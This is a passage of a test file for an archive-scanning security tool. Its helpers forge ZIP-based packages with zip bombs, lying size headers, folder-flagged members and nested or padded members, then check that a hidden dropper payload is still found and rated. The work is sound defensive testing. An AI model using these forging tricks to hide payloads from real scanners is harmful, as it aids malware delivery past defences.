  let off = 0;
  const lh = (name, raw, crc, usize, method) => {
    const h = Buffer.alloc(30);
    h.writeUInt32LE(0x04034b50, 0); h.writeUInt16LE(20, 4); h.writeUInt16LE(method, 8); h.writeUInt16LE(0x21, 12);
    h.writeUInt32LE(crc, 14); h.writeUInt32LE(raw.length, 18); h.writeUInt32LE(usize, 22); h.writeUInt16LE(name.length, 26);
    return Buffer.concat([h, name, raw]);
  };
  for (const e of entries) {
    const name = Buffer.from(e.name);
    const method = e.store ? 0 : 8;
    const raw = e.raw || (e.store ? e.data : zlib.deflateRawSync(e.data));
    const crc = zlib.crc32(e.data);
    let at = e.at;
    if (at == null) { at = off; const b = lh(name, raw, crc, e.data.length, method); parts.push(b); off += b.length; }
    const c = Buffer.alloc(46);
    c.writeUInt32LE(0x02014b50, 0); c.writeUInt16LE(20, 4); c.writeUInt16LE(20, 6); c.writeUInt16LE(method, 10); c.writeUInt16LE(0x21, 14);
    c.writeUInt32LE(crc, 16); c.writeUInt32LE(raw.length, 20); c.writeUInt32LE(e.data.length, 24); c.writeUInt16LE(name.length, 28);
    c.writeUInt32LE(e.extAttr || 0, 38); c.writeUInt32LE(at, 42);
    cds.push(Buffer.concat([c, name]));
  }
  const cd = Buffer.concat(cds);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(cds.length, 8); end.writeUInt16LE(cds.length, 10);
  end.writeUInt32LE(cd.length, 12); end.writeUInt32LE(off, 16);
  return Buffer.concat([...parts, cd, end]);
}
test('ZipRecover: one large file JSZip reads as a folder cannot empty the view: it is left out, the others are analysed, and the row says so', async () => {
  // 33 MiB of zeros (33 KB stored) and the payload, both with the folder
  // attribute.
  const zeros = Buffer.alloc(33 * MiB);
  const buf = forge([
    { name: 'a.bin', data: zeros, extAttr: 0x10 },
    { name: 'notes.txt', data: DROPPER, extAttr: 0x10 },
  ]);
  const r = ZipRecover.read(u8(buf));
  const view = r.views.find(v => v.key === 'hollow');
  assert.deepEqual([...view.entries.map(x => x.name)], ['notes.txt']);
  const built = ZipRecover.build(u8(buf), view.entries);
  assert.ok(built.length <= CAP, String(built.length));
  const inside = await load(built);
  assert.ok(Buffer.from(await InnerFiles.readZipEntry(inside.file('notes.txt'))).equals(DROPPER));
  const row = r.issues.find(x => x.key === 'hollow').text;
  assert.match(row, /^2 files in the archive hold data/);
  assert.match(row, /Loupe lists the data of 1 file among the files inside, as a view of its own; 1 file was left out of it: 1 would take the view past the 32 MiB Loupe analyses of one file$/);
});

test('ZipRecover: a file JSZip reads as a folder that lies inside another one\'s data is counted as left out, never as analysed', () => {
  // A (stored, folder attribute) holds B's local header and data; B has
  // the folder attribute too.
  const braw = zlib.deflateRawSync(DROPPER);
  const bname = Buffer.from('notes.txt');
  const blh = Buffer.alloc(30);
  blh.writeUInt32LE(0x04034b50, 0); blh.writeUInt16LE(20, 4); blh.writeUInt16LE(8, 8); blh.writeUInt16LE(0x21, 12);
  blh.writeUInt32LE(zlib.crc32(DROPPER), 14); blh.writeUInt32LE(braw.length, 18); blh.writeUInt32LE(DROPPER.length, 22); blh.writeUInt16LE(bname.length, 26);
  const pad = Buffer.alloc(64, 0x58);
  const adata = Buffer.concat([pad, blh, bname, braw]);
  const buf = archiveAt([
    { name: 'readme.txt', data: adata, store: true, extAttr: 0x10 },
    { name: 'notes.txt', data: DROPPER, raw: braw, at: 30 + 'readme.txt'.length + pad.length, extAttr: 0x10 },
  ]);
  const r = ZipRecover.read(u8(buf));
  const view = r.views.find(v => v.key === 'hollow');
  assert.deepEqual([...view.entries.map(x => x.name)], ['readme.txt']);
  const row = r.issues.find(x => x.key === 'hollow').text;
  assert.match(row, /^2 files in the archive hold data/);
  assert.match(row, /Loupe lists the data of 1 file among the files inside, as a view of its own; 1 file was left out of it: 1 lies inside the data of another$/);
  assert.ok(!/analysed/.test(row));
});

test('ZipRecover hostile: fifty thousand files JSZip reads as folders are looked at in bounded time; the view holds a count of them', () => {
  const files = [];
  for (let i = 0; i < 50000; i++) files.push({ name: 'f' + String(i).padStart(5, '0'), data: 'x', store: true, extAttr: 0x10 });
  const buf = forge(files);
  const t0 = Date.now();
  const r = ZipRecover.read(u8(buf));
  const view = r.views.find(v => v.key === 'hollow');
  const built = ZipRecover.build(u8(buf), view.entries);
  const ms = Date.now() - t0;
  assert.equal(view.entries.length, PARSER_LIMITS.INNER_MAX_FILES);
  assert.ok(built.length < 64 * 1024, String(built.length));
  assert.ok(ms < 5000, 'took ' + ms + ' ms');
  assert.match(r.issues.find(x => x.key === 'hollow').text, /49700 are past the 300 files the view holds$/);
});

// A manifest that will not be read is said, and the package's files are
// still listed for the contents scan.
const pkg = loadModules(['vendor/jszip.min.js', 'src/constants.js', 'src/renderer-helpers.js', 'src/inner-files.js',
  'src/renderers/protobuf-reader.js', 'src/renderers/x509-renderer.js', 'src/renderers/browserext-renderer.js', 'src/renderers/msix-renderer.js'],
{ expose: ['BrowserExtRenderer', 'MsixRenderer'] });

test('a browser extension whose manifest unpacks past the cap: said, and its files are still listed', async () => {
  const manifest = Buffer.concat([Buffer.from('{"manifest_version":3,"name":"x","version":"1","background":{"service_worker":"bg.js"}}'), Buffer.alloc(17 * MiB, 0x20)]);
  const buf = forge([{ name: 'manifest.json', data: manifest }, { name: 'bg.js', data: DROPPER }]);
  const f = await new pkg.BrowserExtRenderer().analyzeForSecurity(ab(buf), 'e.xpi');
  assert.deepEqual([...(f._innerFiles || []).map(x => x.path)], ['bg.js']);
  assert.ok(said(f).some(x => /^medium: the extension's manifest \(manifest\.json\) was not read$/.test(x)), said(f).join(' | '));
  assert.ok(!said(f).some(x => /could not be opened/.test(x)), said(f).join(' | '));
});

test('an MSIX whose manifest unpacks past the cap: said, and its files are still listed', async () => {
  const manifest = Buffer.concat([Buffer.from('<?xml version="1.0"?><Package/>'), Buffer.alloc(17 * MiB, 0x20)]);
  const buf = forge([{ name: 'AppxManifest.xml', data: manifest }, { name: 'app/run.ps1', data: 'Write-Host hi\n' }, { name: 'app/a.dll', data: 'MZ' }]);
  const f = await new pkg.MsixRenderer().analyzeForSecurity(ab(buf), 'p.msix');
  assert.deepEqual([...(f._innerFiles || []).map(x => x.path)].sort(), ['app/a.dll', 'app/run.ps1']);
  assert.ok(said(f).some(x => /^medium: the package's manifest \(AppxManifest\.xml\) was not read$/.test(x)), said(f).join(' | '));
  assert.ok(!said(f).some(x => /could not be opened/.test(x)), said(f).join(' | '));
});

// ── Through the Node build: listed, analysed, rated ─────────────────────────

const BUNDLE = path.join(__dirname, '..', '..', 'dist', 'loupe-mcp.js');

async function analyse(files) {
  assert.ok(fs.existsSync(BUNDLE), 'dist/loupe-mcp.js is missing: python3 scripts/build.py --node');
  const L = require(BUNDLE);
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'loupe-zipmem-'));
  const roots = L.LoupeFiles.makeRoots([tmp]);
  const an = L.LoupeAnalyser.create({ timeoutMs: 120000, memoryMb: 1024 });
  try {
    const out = {};
    for (const [name, bytes] of files) {
      const file = path.join(tmp, name);
      fs.writeFileSync(file, bytes);
      out[name] = (await an.open(L.LoupeFiles.locate(roots, file), { roots, refresh: true })).entry.report.root;
    }
    return out;
  } finally {
    await an.close();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
}
const member = (root, name) => root.children.find(c => c.kind === 'file' && c.name === name);

test('Node build: a padded script in a ZIP is listed, analysed, and the ZIP rates as the script does alone', async () => {
  const script = fs.readFileSync(path.join(__dirname, '..', '..', 'examples', 'windows-scripts', 'encoded-powershell.bat'));
  const body = Buffer.concat([script, Buffer.alloc(400 * 1024, 0x20), Buffer.from('\r\n')]);
  const zipBytes = forge([{ name: 'run.bat', data: body }]);
  assert.ok(body.length / zlib.deflateRawSync(body).length > 100);
  const r = await analyse([['run.bat', body], ['padded.zip', zipBytes]]);
  const alone = r['run.bat'];
  assert.ok(['medium', 'high', 'critical'].includes(alone.severity), alone.severity);
  const m = member(r['padded.zip'], 'run.bat');
  assert.ok(m, 'run.bat is listed');
  assert.equal(m.analysis.status === 'skipped', false);
  assert.equal(m.severity, alone.severity);
  assert.equal(r['padded.zip'].severity, alone.severity);
});

test('Node build: a bomb member stops at the cap and is said; the member after it is analysed', async () => {
  const script = fs.readFileSync(path.join(__dirname, '..', '..', 'examples', 'windows-scripts', 'encoded-powershell.bat'));
  const zipBytes = forge([
    { name: 'a.bin', data: Buffer.alloc(40 * MiB), cusize: 1000, lusize: 1000 },
    { name: 'run.bat', data: script },
  ]);
  const r = await analyse([['run.bat', script], ['bomb.zip', zipBytes]]);
  const root = r['bomb.zip'];
  const a = member(root, 'a.bin');
  assert.equal(a.analysis.status, 'skipped');
  assert.equal(a.analysis.why, 'size');
  assert.equal(member(root, 'run.bat').severity, r['run.bat'].severity);
  // Said on the archive: what the member's row alone does not explain.
  assert.ok(root.detections.some(d => /unpacks to more than its header declares/.test(d.text) && d.severity === 'medium'));
});

test('Node build: members that inflate to the limits come after the others, so a payload behind them is analysed', async () => {
  const script = fs.readFileSync(path.join(__dirname, '..', '..', 'examples', 'windows-scripts', 'encoded-powershell.bat'));
  // Eight 40 MiB members of zeros (honest headers, over the per-file cap)
  // and eight of 1 MiB, then the payload under a name that says nothing.
  const files = [];
  for (let i = 0; i < 8; i++) files.push({ name: `big${i}.bin`, data: Buffer.alloc(40 * MiB) });
  for (let i = 0; i < 8; i++) files.push({ name: `pad${i}.dat`, data: Buffer.alloc(MiB) });
  files.push({ name: 'notes.txt', data: script });
  const r = await analyse([['notes.txt', script], ['many.zip', forge(files)]]);
  const root = r['many.zip'];
  assert.equal(root.severity, r['notes.txt'].severity);
  const names = root.children.filter(c => c.kind === 'file').map(c => c.name);
  assert.equal(names[0], 'notes.txt');
  assert.equal(names.length, 17);
  const big = member(root, 'big0.bin');
  assert.equal(big.analysis.status, 'skipped');
  assert.equal(big.analysis.why, 'size');
});

test('Node build: what a header hides is analysed: text past the scan\'s text cap, a declared size, an empty file or a folder with data, a name like a view\'s, code behind images', async () => {
  const readme = { name: 'readme.txt', data: 'hello\n' };
  const png = Buffer.from('89504e470d0a1a0a0000000d49484452', 'hex');
  const ext = [{ name: 'manifest.json', data: '{"manifest_version":3,"name":"x","version":"1","background":{"service_worker":"bg.js"}}' }];
  for (let i = 0; i < 310; i++) ext.push({ name: `img/i${String(i).padStart(3, '0')}.png`, data: png, store: true });
  ext.push({ name: 'bg.js', data: Buffer.concat([DROPPER, Buffer.alloc(300 * 1024, 0x20)]) });
  const cases = {
    'padded-past-text-cap.zip': forge([{ name: 'notes.txt', data: Buffer.concat([DROPPER, Buffer.alloc(PARSER_LIMITS.INNER_TEXT_BYTES + 1, 0x20)]) }]),
    'declares-40m.zip': forge([readme, { name: 'notes.txt', data: DROPPER, cusize: 40 * MiB, lusize: 40 * MiB }]),
    'declares-0.zip': forge([readme, { name: 'notes.txt', data: DROPPER, cusize: 0, lusize: 0 }]),
    'zip64-2p32.zip': forge([readme, { name: 'notes.txt', data: DROPPER, cusize: 0xFFFFFFFF, cextra: zip64Size(2 ** 32), lusize: 0xFFFFFFFF, lextra: zip64Size(2 ** 32) }]),
    'folder-attribute.zip': forge([readme, { name: 'run.js', data: DROPPER, extAttr: 0x10 }]),
    'slash-with-data.zip': forge([readme, { name: 'run.js/', data: DROPPER }]),
    'named-like-trailing-view.zip': Buffer.concat([forge([{ name: '[data after the archive]', data: 'decoy\n' }, readme]), DROPPER, Buffer.alloc(1200, 0x20)]),
    'named-like-copies-view.zip': forge([{ name: 'notes.txt', data: DROPPER }, { name: '[other copies of duplicated names]', data: 'decoy\n' }, { name: 'notes.txt', data: 'fine\n' }]),
    'code-behind-images.xpi': forge(ext),
    // A CRX: the ZIP behind its header.
    'declares-0.crx': Buffer.concat([Buffer.from('Cr24'), Buffer.from([3, 0, 0, 0, 0, 0, 0, 0]),
      forge([ext[0], { name: 'bg.js', data: DROPPER, cusize: 0, lusize: 0 }])]),
  };
  const r = await analyse([['dropper.js', DROPPER]].concat(Object.entries(cases)));
  const alone = r['dropper.js'].severity;
  assert.equal(alone, 'critical');
  for (const name of Object.keys(cases)) assert.equal(r[name].severity, alone, name);
  // Past the text cap: analysed as far as it, and its row says the rest was not.
  const m = member(r['padded-past-text-cap.zip'], 'notes.txt');
  assert.equal(m.analysis.status, 'incomplete');
  assert.match(JSON.stringify(m), /only the first 2 MiB of its text were searched/);
  // Declared as 40 MiB: read, and analysed.
  assert.notEqual(member(r['declares-40m.zip'], 'notes.txt').analysis.status, 'skipped');
  // Data JSZip drops is a member of its own, said on the archive.
  for (const name of ['declares-0.zip', 'zip64-2p32.zip', 'folder-attribute.zip', 'slash-with-data.zip', 'declares-0.crx']) {
    assert.ok(member(r[name], '[files ZIP libraries read as empty or as folders]'), name);
    assert.ok(r[name].detections.some(d => /data that some ZIP readers do not extract/.test(d.text) && d.severity === 'medium'), name);
  }
  assert.ok(member(r['named-like-trailing-view.zip'], '[data after the archive 2]'));
});

// ── Members that declare more than the per-file cap, in the scan ───────────

test('fromZip: a member whose header declares more than the per-file cap is tried after every member that declares less, code or not', async () => {
  const z = Buffer.alloc(CAP + MiB);
  const files = [
    { name: 'big.js', data: z },
    { name: 'img.png', data: Buffer.from('89504e47', 'hex'), store: true },
    { name: 'notes.txt', data: 'hello' },
    // Declares more and holds less: still read when its turn comes.
    { name: 'd1.js', data: DROPPER, cusize: CAP + 1, lusize: CAP + 1 },
  ];
  for (const codeFirst of [false, true]) {
    const list = InnerFiles.fromZip(await load(forge(files)), null, { codeFirst });
    const paths = [...list.map(x => x.path)];
    assert.deepEqual(paths.slice(2).sort(), ['big.js', 'd1.js'], String(codeFirst));
    assert.ok(Buffer.from(await list[paths.indexOf('d1.js')].read()).equals(DROPPER));
  }
});

test('the scan: what a refused read of a member that declares more than the per-file cap inflated is charged to no budget; one that declares less is charged to the archive budget', { timeout: 60000 }, async () => {
  // The archive budget: 40 MiB, so one refused read charged to it would
  // leave no room for the next archive's member.
  let used = 0;
  const room = 40 * MiB;
  const agg = {
    decoded(n) { used += n; return used <= room; },
    get bytesLeft() { return Math.max(0, room - used); },
    decodedReason: 'spent',
  };
  const dec = new CodecBudget();
  ctx.window = { app: { _archiveBudget: agg, _decodeBudget: dec } };
  try {
    const big = Buffer.alloc(CAP + MiB);
    const list = InnerFiles.fromZip(await load(forge([
      { name: 'a.bin', data: big }, { name: 'b.bin', data: big }, { name: 'run.js', data: DROPPER },
    ])));
    assert.deepEqual([...list.map(x => [x.path, !!x.overCap])], [['run.js', false], ['a.bin', true], ['b.bin', true]]);
    assert.equal((await list[0].read()).length, DROPPER.length);
    const far = { deadline: Date.now() + 600000 };
    await assert.rejects(list[1].read(far), (e) => e.innerWhy === 'size');
    await assert.rejects(list[2].read(far), (e) => e.innerWhy === 'size');
    // Neither the archive budget nor the decode budget.
    assert.equal(used, DROPPER.length);
    assert.equal(dec.used, 0);
    // A member of another archive under the same budget still comes out.
    const next = InnerFiles.fromZip(await load(forge([{ name: 'x.txt', data: Buffer.alloc(30 * MiB, 0x41) }])));
    assert.equal((await next[0].read()).length, 30 * MiB);
    // A member that declares less and unpacks past the cap: charged to the
    // archive budget, as a reader that trusts the header charges it.
    used = 0;
    const [lying] = InnerFiles.fromZip(await load(forge([{ name: 'l.bin', data: big, cusize: 1000, lusize: 1000 }])));
    assert.equal(lying.overCap, undefined);
    await assert.rejects(lying.read(), (e) => e.innerWhy === 'size');
    assert.ok(used > CAP, String(used));
    assert.equal(dec.used, 0);
  } finally {
    delete ctx.window;
  }
});

test('the scan: a member that declares more than the per-file cap is read under the clock it is given, and stops there', { timeout: 60000 }, async () => {
  const zip = await load(forge([{ name: 'big.bin', data: Buffer.alloc(CAP + MiB) }, { name: 'small.txt', data: DROPPER, cusize: CAP + 1, lusize: CAP + 1 }]));
  const opened = countReads(zip);
  const list = InnerFiles.fromZip(zip);
  // A clock run out: not opened.
  await assert.rejects(list[0].read({ deadline: Date.now() - 1 }), (e) => e.innerWhy === 'unpacktime');
  assert.deepEqual(opened, []);
  // A clock that runs out during the read: stopped there.
  const inflated = countInflated(zip);
  await assert.rejects(list[0].read({ signal: { get aborted() { return inflated.total > 4 * MiB; } } }), (e) => e.innerWhy === 'unpacktime');
  assert.ok(inflated.total <= 5 * MiB, String(inflated.total));
  // Within it: read as any other.
  assert.ok(Buffer.from(await list[1].read({ deadline: Date.now() + 600000 })).equals(DROPPER));
});

test('a size declared as 2^31 or more is the unsigned number it is: listed with the members past the cap, and said as such', async () => {
  // JSZip reads the 32-bit field as a signed number: 2^31 comes out as
  // -2,147,483,648 and 2^32 - 2 as -2.
  const files = [
    { name: 'd1.js', data: DROPPER, cusize: 2 ** 31, lusize: 2 ** 31 },
    { name: 'd2.js', data: DROPPER, cusize: 2 ** 32 - 2, lusize: 2 ** 32 - 2 },
    { name: 'notes.txt', data: 'hello' },
  ];
  const zip = await load(forge(files));
  assert.equal(zip.file('d2.js')._data.uncompressedSize, -2);
  assert.equal(InnerFiles.declared(zip.file('d2.js')), 2 ** 32 - 2);
  const f = {};
  const list = InnerFiles.fromZip(zip, null, { findings: f });
  assert.deepEqual([...list.map(x => [x.path, !!x.overCap])], [['notes.txt', false], ['d1.js', true], ['d2.js', true]]);
  assert.ok(Buffer.from(await list[1].read()).equals(DROPPER));
  assert.ok(Buffer.from(await list[2].read()).equals(DROPPER));
  assert.equal(f.incomplete.length, 1);
  assert.match(f.incomplete[0].why, /^d1\.js: its header declares 2,147,483,648 bytes; it unpacks to /);
});

test('JAR descriptors: the reads stop once 1 MiB has come out, what is tried counted, so descriptors that do not compress do not spend it four times over', async () => {
  // Five descriptors of 60,000 random bytes (stored deflate blocks), then
  // the one that names a class.
  const files = [{ name: 'META-INF/MANIFEST.MF', data: 'Manifest-Version: 1.0\r\n' }];
  for (let i = 0; i < 5; i++) files.push({ name: `META-INF/services/a${i}`, data: require('node:crypto').randomBytes(60000) });
  files.push({ name: 'META-INF/services/z.Real', data: 'z.Real\n' });
  const buf = forge(files);
  let seen = null;
  const orig = JavaBehaviour.entryClasses;
  JavaBehaviour.entryClasses = (attrs, texts) => { seen = Object.keys(texts); return orig(attrs, texts); };
  try {
    const f = { externalRefs: [], interestingStrings: [], metadata: {}, risk: 'low' };
    await new JarRenderer()._analyzeJar(f, await load(buf), new Uint8Array(buf), 'x.jar', []);
  } finally {
    JavaBehaviour.entryClasses = orig;
  }
  assert.ok(seen.includes('META-INF/services/z.Real'), String(seen));
});
